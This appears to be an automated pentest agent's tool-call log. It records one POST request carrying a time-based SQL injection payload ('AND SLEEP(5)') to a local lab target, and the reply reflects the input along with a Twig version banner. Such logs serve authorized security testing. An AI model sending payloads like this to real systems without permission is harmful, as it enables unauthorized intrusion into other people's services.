# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: sqli_error_time_test
- **Call ID**: 3ENYP7UmjjFdb9WE7TITWWkGBuC

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=test' AND SLEEP(5)-- -
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8080/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/)
[info] request packet (272 bytes):
POST / HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 33
Content-Type: application/x-www-form-urlencoded

name=test%27+AND+SLEEP%285%29--+-
[info] remote 127.0.0.1:8080 is open
[info] dns: 187ns, connect: 731.838µs, server: 14.965384ms, total: 16.206481ms
[info] response: HTTP/1.1 200 OK (body size: 195)
[info] request packet [size:272] saved to /home/djx/yakit-projects/temp/http-request-1484337733.txt
[info] response packet [size:393] saved to /home/djx/yakit-projects/temp/http-response-744750581.txt
[info] response packet (393 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 02:07:46 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 195

<strong>test' AND SLEEP(5)-- - is in stock! Come back and test another one. </strong><br/>Twig version: 1.19.0<br/>Loaded extension: core, escaper, optimizer<br/><br/><a href="index.php">Back</a>
``````````

## STDERR

(empty)
